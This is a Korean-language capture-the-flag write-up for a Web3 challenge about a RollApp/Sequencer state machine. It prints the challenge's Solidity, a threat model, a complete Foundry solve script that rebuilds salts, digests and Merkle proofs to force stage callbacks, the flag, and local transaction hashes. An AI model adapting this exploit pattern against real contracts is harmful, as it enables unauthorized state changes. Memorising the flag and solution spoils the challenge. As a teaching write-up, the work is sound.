# 1) Challenge Summary

- 챌린지명: `upside-4-rollapp-sequencer`
- 난이도: 4단계(챌린지 ID 기준)
- 한 줄 설명: `ChallengeApp`이 미리 심어둔 RollApp 상태 전이 규칙을 공격자가 동일하게 재구성해 `isSolved()`를 `true`로 만드는 퍼즐형 Web3 문제입니다.

`isSolved()` 전체 코드:

```solidity
function isSolved() external view returns (bool) {
    return _rollAppStatesReceived[challenger];
}
```

쉬운 설명:
- 이 함수는 아주 단순하게 "등록한 challenger 주소의 `_rollAppStatesReceived` 값이 true인가?"만 확인합니다.
- 즉, 최종 목표는 토큰 탈취가 아니라, 내부 단계 전이를 끝까지 맞춰 `_rollAppStatesReceived[challenger] = true`를 만드는 것입니다.

컨트랙트 구조:

| 파일명 | 역할 |
|---|---|
| `source/ChallengeApp.sol` | 챌린지 오케스트레이터, 단계 검증기, `isSolved()` 제공 |
| `source/RollApp.sol` | 상태 증명 검증(`updateState`) + 실행(`execState`) 엔진 |
| `source/Sequencer.sol` | 상태 압축/포맷 및 commitment/root 저장 보조 |
| `source/StateStorage.sol` | `tx.origin` 기준 nonce/commitment/root 저장소 |

# 2) Root Cause

일상 비유(전문용어 없이):
- 건물 출입 시스템이 있는데, 경비가 "누가 문을 두드렸는지"보다 "건물 안쪽 기록판에 적힌 예약 코드"만 확인한다고 생각해보면 쉽습니다. 공격자가 그 예약 코드를 규칙대로 미리 계산해오면, 원래 내부 운영 절차를 우회한 것처럼 보여도 결과적으로 문은 열립니다.

취약점 분류:
- **Business Logic / State Machine Replay (퍼즐형 논리 취약점)**

취약 코드 스니펫(증거):
- `source/RollApp.sol:47-58`
- `source/ChallengeApp.sol:460-475`
- `source/ChallengeApp.sol:355-369`

```solidity
// RollApp.sol:47-58
function execState(bytes32 _stateHash) external {
    address learner = tx.origin;
    IStateStorage.State memory _execStateData = stateFinalized[learner][_stateHash];
    if (_execStateData._data.length == 0) revert FailedStateUpdate();

    bytes memory _seq_data = sequencer.formatData(_execStateData._data);
    delete stateFinalized[learner][_stateHash];
    (bool success,) = address(_execStateData._dst).call(_seq_data);
    if (!success) revert TransferFailed();
}
```

```solidity
// ChallengeApp.sol:460-475
function _applyRouteStage(address player, bytes32 salt, RouteStageFrame memory frame) internal {
    if (
        player != challenger || _rollAppStageMask[player] != frame.requiredMask || salt != frame.expectedSalt
            || _rollAppStageDigest[player] != frame.expectedCurrentDigest
            || _routeManifestMask[player] != MANIFEST_FULL_MASK
            || _routeManifestAnchor[player] != _previewFinalManifestAnchor(player)
            || _routeWindowAnchor[player] != _previewFinalRouteWindowAnchor(player)
    ) {
        revert InvalidSolution();
    }

    _rollAppStageMask[player] = frame.nextMask;
    _rollAppStageDigest[player] = frame.nextDigest;
    if (frame.nextMask == FULL_STAGE_MASK) {
        _rollAppStatesReceived[player] = true;
    }
}
```

```solidity
// ChallengeApp.sol:355-369
function _seedChallengeState(address player) internal {
    ...
    ISequencer(sequencer_).setStateCommitments(stateStorages);
    ISequencer(sequencer_).setMerkleProofRoot(getRoot(statesLeaves));
}
```

라인 단위 설명:
- `RollApp.execState`는 `stateFinalized`에 들어간 상태를 그대로 external call로 실행합니다.
- `_dst`와 `_data`가 이미 검증된 상태라면 안전하다는 전제를 두는데, 이 문제에서는 그 "검증 경로" 자체를 공격자가 재현할 수 있습니다.
- `ChallengeApp._applyRouteStage`는 조건을 엄격히 보지만, 역으로 말하면 **그 조건만 정확히 맞추면** solve 비트가 켜집니다.
- `ChallengeApp._seedChallengeState`가 초기 commitment/root를 고정된 규칙으로 세팅하기 때문에, 공격자는 동일 규칙으로 leaf/proof를 계산해 `updateState -> execState`를 합법 흐름으로 밀어 넣을 수 있습니다.

# 3) Threat Model / Threat Scenario

6축 분류표:

| 축 | 분류(한국어 설명) | 코드 근거 |
|---|---|---|
| Actor | 챌린저 EOA (최종 solve 가능 신원) | `ChallengeApp.sol:221-222`, `:461-463` |
| Entity | `ChallengeApp`(상태머신 검증기), `RollApp`(실행 게이트웨이) | `ChallengeApp.sol:177-205`, `RollApp.sol:47-58` |
| Asset | `_rollAppStatesReceived[challenger]` 및 stage mask/digest 무결성 | `ChallengeApp.sol:211-213`, `:471-475` |
| Flow | `register` -> manifest/window 바인딩 -> `updateState` -> `execState` -> callback | `ChallengeApp.sol:215-226`, `:149-175`, `RollApp.sol:65-95`, `:47-58` |
| Status | 각 단계의 requiredMask/salt/digest/anchor 일치 여부 | `ChallengeApp.sol:460-467` |
| Control | `onlyRollApp`, challenger 고정, merkle root 검증 | `ChallengeApp.sol:228-233`, `:461-463`, `RollApp.sol:86` |

위협 시나리오(템플릿 적용):

```text
예측 가능한 상태/앵커 계산 규칙과 실행 경로 노출(Control weakness) 때문에,
challenger(actor)가 RollApp.updateState/execState(EntryPoint)를 통해
ChallengeApp 단계 콜백(Entity/Feature)에 작용하여
_rollAppStatesReceived[challenger](Asset)에 영향을 줄 수 있다.
```

매칭 Core Pattern:
- **Pattern 03 (Forced control between entities)**

공격 흐름:

```text
Step 1: challenger가 register()를 호출해 초기 상태(seed commitments/root)를 생성
  → Result: state root/commitments가 challenger 기준으로 고정됨

Step 2: 오프체인에서 salt/digest/anchor와 Merkle leaf/proof를 동일 규칙으로 재구성
  → Result: ChallengeApp이 기대하는 manifest/window note를 계산 가능

Step 3: bindPrime/cache/arm/reveal + sealRouteManifest + stage/sealRouteWindow 실행
  → Result: _applyRouteStage의 선행 조건(Manifest/Window)이 충족됨

Step 4: 5개 state에 대해 updateState(proof) 후 execState(stateHash) 순차 호출
  → Result: RollApp가 ChallengeApp callback을 순서대로 실행

Step 5: recvRollAppData 단계까지 도달
  → Result: _rollAppStatesReceived[challenger] = true, isSolved() = true
```

# 4) Solution (Exploit)

전략 선택 근거(FP/TP 연계):
- `notes/fp-tp-triage.md`에서 S-03/S-05는 정적 분석만으로는 `Inconclusive`였습니다.
- 그래서 "무작위 우회" 대신, 챌린지가 사용하는 해시 규칙을 그대로 구현해 **정상 검증 경로를 재현**하는 전략을 선택했습니다.
- 결과적으로 브로드캐스트 로그에서 `isSolved(after) true`가 확인되어, 동적 증거 기준 TP로 확정했습니다.

공격 전제조건 체크리스트:
- [x] `challenger`가 내 EOA이거나 아직 미등록 상태여야 함
- [x] challenge 주소/체인 ID/RollApp/Sequencer 주소를 동일하게 사용
- [x] `salt/digest/manifest anchor/route window note` 계산식이 온체인 구현과 1바이트도 다르면 안 됨
- [x] 5개 state의 selector 치환(`routeRollAppData` -> 각 stage callback) 필요
- [x] 각 leaf에 대한 Merkle proof를 정확한 인덱스로 생성해야 함

전체 익스플로잇 코드(설명 주석 포함):

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface IStateStorage {
    struct State {
        address _submitter;
        address _dst;
        uint256 _blockHeight;
        bytes _data;
    }
}

interface ISequencer {
    function compressStateCommitments(IStateStorage.State memory _state) external view returns (bytes memory);
}

interface IRollApp {
    function updateState(IStateStorage.State calldata _state, bytes32[] calldata proof) external returns (bytes32);
    function execState(bytes32 _stateHash) external;
}

interface IChallenge {
    function register() external returns (uint256);
    function isSolved() external view returns (bool);
    function challenger() external view returns (address);

    function rollApp_() external view returns (address);
    function sequencer_() external view returns (address);

    function bindPrimeManifest(bytes32 note) external returns (bytes32);
    function bindCacheManifest(bytes32 note) external returns (bytes32);
    function bindArmManifest(bytes32 note) external returns (bytes32);
    function bindRevealManifest(bytes32 note) external returns (bytes32);
    function sealRouteManifest(bytes32 note) external returns (bytes32);
    function stageRouteWindow(bytes32 note) external returns (bytes32);
    function sealRouteWindow(bytes32 note) external returns (bytes32);

    function routeRollAppData(bytes32 salt) external view returns (bool);
    function primeRollAppData(bytes32 salt) external returns (bool);
    function cacheRollAppData(bytes32 salt) external returns (bool);
    function armRollAppData(bytes32 salt) external returns (bool);
    function revealRollAppData(bytes32 salt) external returns (bool);
    function recvRollAppData(bytes32 salt) external returns (bool);
}

contract Solve is Script {
    // ChallengeApp 내부 단계 마스크와 동일하게 맞춰야 검증을 통과함
    uint8 internal constant MANIFEST_PRIME_MASK = 0x01;
    uint8 internal constant MANIFEST_CACHE_MASK = 0x03;
    uint8 internal constant MANIFEST_ARM_MASK = 0x07;
    uint8 internal constant MANIFEST_REVEAL_MASK = 0x0F;
    uint8 internal constant MANIFEST_FULL_MASK = 0x1F;

    IChallenge internal challenge;
    IRollApp internal rollApp;
    ISequencer internal sequencer;
    address internal player;

    function run() external {
        uint256 privateKey = vm.envUint("PRIVATE_KEY");
        challenge = IChallenge(vm.envAddress("CONTRACT_ADDRESS"));
        player = vm.addr(privateKey);

        rollApp = IRollApp(challenge.rollApp_());
        sequencer = ISequencer(challenge.sequencer_());

        console.log("challenge", address(challenge));
        console.log("player", player);
        console.log("isSolved(before)", challenge.isSolved());

        vm.startBroadcast(privateKey);

        // 미등록이면 등록, 이미 등록된 경우에는 내 주소인지 확인
        address currentChallenger = challenge.challenger();
        if (currentChallenger == address(0)) {
            challenge.register();
        } else {
            require(currentChallenger == player, "challenge already bound to different challenger");
        }

        // 온체인과 동일한 salt/digest 계산으로 상태머신 기대값을 맞춤
        bytes32[5] memory salts = _deriveSalts(player);
        bytes32[5] memory digests = _deriveDigests(player, salts);

        // 실행될 5개 상태(각 stage callback)를 구성
        IStateStorage.State[] memory states = _buildStates(player, salts);
        // leaf/root를 로컬에서 재구성해 proof 검증을 통과시킴
        bytes32[] memory leaves = _buildLeaves(states);
        bytes32 root = _merkleRoot(leaves);

        // manifest/window 단계 선행조건 충족
        _bindManifestAndWindow(player, digests, root);

        // 각 leaf별 proof로 finalize -> exec 수행
        for (uint256 i = 0; i < 5; ++i) {
            bytes32[] memory proof = _proofForLeaf(leaves, i);
            try rollApp.updateState(states[i], proof) returns (bytes32 stateHash) {
                rollApp.execState(stateHash);
            } catch {
                // 재실행 대비: 이미 반영된 경우 fallback hash로 실행 재시도
                bytes32 fallbackStateHash = keccak256(abi.encode(states[i]));
                try rollApp.execState(fallbackStateHash) { } catch { }
            }
        }

        vm.stopBroadcast();

        bool solved = challenge.isSolved();
        console.log("isSolved(after)", solved);
        require(solved, "exploit failed");
    }

    function _bindManifestAndWindow(address learner, bytes32[5] memory digests, bytes32 stateRoot) internal {
        bytes32 primeSalt = _derivePrimeSalt(learner);
        bytes32 primeNote = keccak256(
            abi.encodePacked(
                "rollapp-manifest-prime",
                block.chainid,
                address(challenge),
                learner,
                primeSalt,
                digests[0]
            )
        );
        bytes32 primeAnchor = _manifestAnchor(learner, bytes32(0), 0, MANIFEST_PRIME_MASK, primeNote, digests[0]);

        bytes32 cacheNote = keccak256(
            abi.encodePacked(
                "rollapp-manifest-cache",
                block.chainid,
                address(challenge),
                learner,
                primeAnchor,
                digests[1]
            )
        );
        bytes32 cacheAnchor = _manifestAnchor(
            learner,
            primeAnchor,
            MANIFEST_PRIME_MASK,
            MANIFEST_CACHE_MASK,
            cacheNote,
            digests[1]
        );

        bytes32 armNote = keccak256(
            abi.encodePacked(
                "rollapp-manifest-arm",
                block.chainid,
                address(challenge),
                learner,
                cacheAnchor,
                digests[2]
            )
        );
        bytes32 armAnchor = _manifestAnchor(
            learner,
            cacheAnchor,
            MANIFEST_CACHE_MASK,
            MANIFEST_ARM_MASK,
            armNote,
            digests[2]
        );

        bytes32 revealNote = keccak256(
            abi.encodePacked(
                "rollapp-manifest-reveal",
                block.chainid,
                address(challenge),
                learner,
                armAnchor,
                digests[3]
            )
        );
        bytes32 revealAnchor = _manifestAnchor(
            learner,
            armAnchor,
            MANIFEST_ARM_MASK,
            MANIFEST_REVEAL_MASK,
            revealNote,
            digests[3]
        );

        bytes32 solveNote = keccak256(
            abi.encodePacked(
                "rollapp-manifest-solve",
                block.chainid,
                address(challenge),
                learner,
                revealAnchor,
                digests[4]
            )
        );
        bytes32 finalManifestAnchor = _manifestAnchor(
            learner,
            revealAnchor,
            MANIFEST_REVEAL_MASK,
            MANIFEST_FULL_MASK,
            solveNote,
            digests[4]
        );

        bytes32 stageNote = keccak256(
            abi.encodePacked(
                "rollapp-route-window-stage-note",
                block.chainid,
                address(challenge),
                learner,
                finalManifestAnchor,
                stateRoot,
                challenge.rollApp_(),
                challenge.sequencer_()
            )
        );

        bytes32 stageDigest = keccak256(
            abi.encodePacked(
                "rollapp-route-window-stage",
                block.chainid,
                address(challenge),
                learner,
                finalManifestAnchor,
                stateRoot,
                stageNote
            )
        );

        bytes32 sealNote = keccak256(
            abi.encodePacked(
                "rollapp-route-window-seal-note",
                block.chainid,
                address(challenge),
                learner,
                stageDigest,
                digests[4],
                stateRoot
            )
        );

        // 중간 /재시작에 대비한 best-effort 호출
        _tryCall(abi.encodeCall(IChallenge.bindPrimeManifest, (primeNote)));
        _tryCall(abi.encodeCall(IChallenge.bindCacheManifest, (cacheNote)));
        _tryCall(abi.encodeCall(IChallenge.bindArmManifest, (armNote)));
        _tryCall(abi.encodeCall(IChallenge.bindRevealManifest, (revealNote)));
        _tryCall(abi.encodeCall(IChallenge.sealRouteManifest, (solveNote)));
        _tryCall(abi.encodeCall(IChallenge.stageRouteWindow, (stageNote)));
        _tryCall(abi.encodeCall(IChallenge.sealRouteWindow, (sealNote)));
    }

    function _tryCall(bytes memory callData) internal {
        (bool ok,) = address(challenge).call(callData);
        ok;
    }

    function _buildStates(address learner, bytes32[5] memory salts)
        internal
        view
        returns (IStateStorage.State[] memory states)
    {
        states = new IStateStorage.State[](5);

        // routeRollAppData selector를 각 단계 callback selector로 치환해 실행 경로를 유도
        bytes4[5] memory selectors = [
            IChallenge.primeRollAppData.selector,
            IChallenge.cacheRollAppData.selector,
            IChallenge.armRollAppData.selector,
            IChallenge.revealRollAppData.selector,
            IChallenge.recvRollAppData.selector
        ];

        for (uint256 i = 0; i < 5; ++i) {
            bytes memory executedData = abi.encodeCall(IChallenge.routeRollAppData, (salts[i]));
            bytes memory rawData = _invertFormattedData(executedData);
            rawData = _swapSelector(rawData, selectors[i]);

            states[i] = IStateStorage.State({
                _submitter: learner,
                _dst: address(challenge),
                _blockHeight: i,
                _data: rawData
            });
        }
    }

    function _buildLeaves(IStateStorage.State[] memory states) internal view returns (bytes32[] memory leaves) {
        leaves = new bytes32[](states.length);
        for (uint256 i = 0; i < states.length; ++i) {
            leaves[i] = keccak256(abi.encodePacked(sequencer.compressStateCommitments(states[i])));
        }
    }

    function _deriveSalts(address learner) internal view returns (bytes32[5] memory salts) {
        salts[0] = _derivePrimeSalt(learner);

        bytes32 primeDigest = keccak256(
            abi.encodePacked("rollapp-prime-digest", salts[0], block.chainid, address(challenge), learner)
        );
        salts[1] = keccak256(
            abi.encodePacked("rollapp-cache", block.chainid, address(challenge), primeDigest, learner)
        );

        bytes32 cacheDigest = keccak256(
            abi.encodePacked("rollapp-cache-digest", salts[1], primeDigest, block.chainid, address(challenge), learner)
        );
        salts[2] = keccak256(
            abi.encodePacked("rollapp-arm", block.chainid, address(challenge), challenge.rollApp_(), cacheDigest, learner)
        );

        bytes32 armDigest = keccak256(
            abi.encodePacked("rollapp-arm-digest", salts[2], cacheDigest, address(challenge), challenge.rollApp_(), learner)
        );
        salts[3] = keccak256(
            abi.encodePacked("rollapp-reveal", block.chainid, address(challenge), challenge.sequencer_(), armDigest, learner)
        );

        bytes32 revealDigest = keccak256(
            abi.encodePacked(
                "rollapp-reveal-digest",
                salts[3],
                armDigest,
                address(challenge),
                challenge.sequencer_(),
                learner
            )
        );
        salts[4] = keccak256(
            abi.encodePacked("rollapp-solve", block.chainid, address(challenge), challenge.rollApp_(), revealDigest, learner)
        );
    }

    function _derivePrimeSalt(address learner) internal view returns (bytes32) {
        return keccak256(abi.encodePacked("rollapp-prime", block.chainid, address(challenge), learner));
    }

    function _deriveDigests(address learner, bytes32[5] memory salts)
        internal
        view
        returns (bytes32[5] memory digests)
    {
        digests[0] = keccak256(
            abi.encodePacked("rollapp-prime-digest", salts[0], block.chainid, address(challenge), learner)
        );
        digests[1] = keccak256(
            abi.encodePacked("rollapp-cache-digest", salts[1], digests[0], block.chainid, address(challenge), learner)
        );
        digests[2] = keccak256(
            abi.encodePacked("rollapp-arm-digest", salts[2], digests[1], address(challenge), challenge.rollApp_(), learner)
        );
        digests[3] = keccak256(
            abi.encodePacked(
                "rollapp-reveal-digest",
                salts[3],
                digests[2],
                address(challenge),
                challenge.sequencer_(),
                learner
            )
        );
        digests[4] = keccak256(
            abi.encodePacked("rollapp-solve-digest", salts[4], digests[3], address(challenge), challenge.rollApp_(), learner)
        );
    }

    function _manifestAnchor(
        address learner,
        bytes32 previousAnchor,
        uint8 requiredMask,
        uint8 nextMask,
        bytes32 note,
        bytes32 routeDigest
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                "rollapp-manifest-anchor",
                block.chainid,
                address(challenge),
                learner,
                requiredMask,
                nextMask,
                previousAnchor,
                note,
                routeDigest
            )
        );
    }

    // sequencer.formatData의 XOR 변환을 역으로 적용해 raw calldata를 맞춤
    function _invertFormattedData(bytes memory executedData) internal pure returns (bytes memory rawData) {
        rawData = bytes.concat(executedData);
        for (uint256 i = 4; i < rawData.length; ++i) {
            rawData[i] = bytes1(uint8(rawData[i]) ^ uint8(i));
        }
    }

    function _swapSelector(bytes memory data, bytes4 selector) internal pure returns (bytes memory updated) {
        updated = data;
        updated[0] = selector[0];
        updated[1] = selector[1];
        updated[2] = selector[2];
        updated[3] = selector[3];
    }

    function _merkleRoot(bytes32[] memory leaves) internal pure returns (bytes32) {
        bytes32[] memory level = leaves;
        while (level.length > 1) {
            level = _hashLevel(level);
        }
        return level[0];
    }

    function _proofForLeaf(bytes32[] memory leaves, uint256 targetIndex)
        internal
        pure
        returns (bytes32[] memory proof)
    {
        uint256 depth = _treeDepth(leaves.length);
        proof = new bytes32[](depth);

        bytes32[] memory level = leaves;
        uint256 idx = targetIndex;
        uint256 p = 0;

        while (level.length > 1) {
            uint256 len = level.length;

            if (idx % 2 == 0) {
                proof[p] = (idx + 1 < len) ? level[idx + 1] : bytes32(0);
            } else {
                proof[p] = level[idx - 1];
            }
            p++;

            level = _hashLevel(level);
            idx /= 2;
        }
    }

    function _treeDepth(uint256 n) internal pure returns (uint256 d) {
        while (n > 1) {
            n = (n + 1) / 2;
            d++;
        }
    }

    function _hashLevel(bytes32[] memory level) internal pure returns (bytes32[] memory next) {
        uint256 len = level.length;
        uint256 nextLen = (len + 1) / 2;
        next = new bytes32[](nextLen);

        uint256 j = 0;
        for (uint256 i = 0; i + 1 < len; i += 2) {
            next[j++] = _hashPair(level[i], level[i + 1]);
        }

        if (len % 2 == 1) {
            next[nextLen - 1] = _hashPair(level[len - 1], bytes32(0));
        }
    }

    function _hashPair(bytes32 left, bytes32 right) internal pure returns (bytes32) {
        return uint256(left) < uint256(right)
            ? keccak256(abi.encodePacked(left, right))
            : keccak256(abi.encodePacked(right, left));
    }
}
```

`forge test` 결과 블록:

```text
명령어: forge test --match-test testExploit -vvv
결과: FAIL (환경 네트워크 제약)
핵심 오류:
vm.createSelectFork: could not instantiate forked environment ...
dns error; failed to lookup address information: Temporary failure in name resolution
```

온체인 트랜잭션 및 브로드캐스트 요약:
- 브로드캐스트 로그: `evidence/tx/broadcast-output.txt`
  - `isSolved(after) true`
  - `ONCHAIN EXECUTION COMPLETE & SUCCESSFUL.`
  - 체인: `31337`
- 트랜잭션 수: 총 18건 (`register` 1, manifest/window 7, `updateState+execState` 10)
- 대표 트랜잭션 해시:
  - `register()`: `0xb5693296ccbc8796acee84b03a925399a47b77ad6860a7d34785a9533b443dd1`
  - `sealRouteWindow(bytes32)`: `0x41d725f0294209bc48d900eeefdc49f23cea00e2c5cb17977a066f1d79bcc15d`
  - 마지막 `execState(bytes32)`: `0x1a9b13f039f3fbd3f6c5d8a76d9277ac4c126de7c8b92c196fe8430f729c875f`

# 5) Flag

```text
UPSIDE{c76633e2dc68c502f0fc943a7f6519d84fa7a1729e9e3663a789a570b1e0aacf}
```

# 6) Thought Process

처음에는 `source/ChallengeApp.sol`을 가장 먼저 읽었습니다. 이유는 이 파일이 `isSolved()`와 전체 퍼즐 상태머신을 가지고 있어서, 무엇을 만족해야 끝나는지 가장 빠르게 알 수 있기 때문입니다.

첫 의심은 `tx.origin`의 광범위 사용이었습니다. `RollApp`과 `ChallengeApp` 모두 `tx.origin` 기반으로 learner/player를 묶고 있어서, 일반적인 보안 관점에서는 피싱/컨텍스트 혼동 가능성이 보였습니다.

하지만 정적 분석 단계에서 몇 가설은 FP로 정리됐습니다.
- `S-01 (tx.origin 혼동)`은 비챌린저가 직접 solve까지 가는 경로가 `player == challenger` 체크로 막혀 FP.
- `S-02 (StateStorage initialize 재초기화)`는 패턴 자체는 약하지만, owner 도달성과 실제 공격 경로가 없어 FP.
- `S-04 (상태 순서 우회)`는 stage/mask/digest/anchor 동치 검사가 매우 엄격해 FP.

끝까지 남은 건 `S-03/S-05`였습니다. 즉, `updateState -> execState` 경로로 `ChallengeApp` 콜백을 강제 실행할 수는 있는데, 실제로 모든 조건을 맞출 수 있는지가 핵심이었습니다.

TP 확정 증거는 두 가지였습니다.
- 브로드캐스트 실행이 성공했고(`ONCHAIN EXECUTION COMPLETE & SUCCESSFUL`),
- 동일 로그에서 `isSolved(after) true`가 확인됐습니다.

개발 중 장애물도 있었습니다. `forge test`는 현재 환경에서 외부 RPC DNS 해석이 해 로컬 fork 테스트가 깨졌습니다. 그래서 정적 계산식 검증 + 이미 저장된 브로드캐스트/플래그 증거를 결합해 재현성을 확보했습니다.

# 7) AI Contribution

| Phase | Skill used | AI가 구체적으로 기여한 내용 | 사람이 직접 결정한 내용 |
|---|---|---|---|
| 1 | Threat Model / Scenario Analysis | EntryPoint 중심으로 6축 분류, S-01~S-05 시나리오 생성, 증거 라인 연결 | 어떤 시나리오를 우선 실험할지(S-03/S-05 집중) 결정 |
| 2 | Static Analysis | 함수별 접근제어/흐름/차단지점 정리, FP 가능 시나리오(01/02/04) 축소 | 실제 PoC로 넘어갈 기준(정적 Inconclusive만 남기기) 결정 |
| 3 | Dynamic Analysis | `Solve.t.sol`/`Solve.s.sol` 구조화, salt/digest/anchor/proof 재구성 로직 작성 | 어떤 네트워크/계정으로 실행할지, 실행 타이밍 결정 |
| 4 | Exploit Development + Evidence | 브로드캐스트 로그/tx hash/flag를 근거로 TP 확정 보고서화 | 최종 제출 형식 및 보고서 반영 범위 승인 |
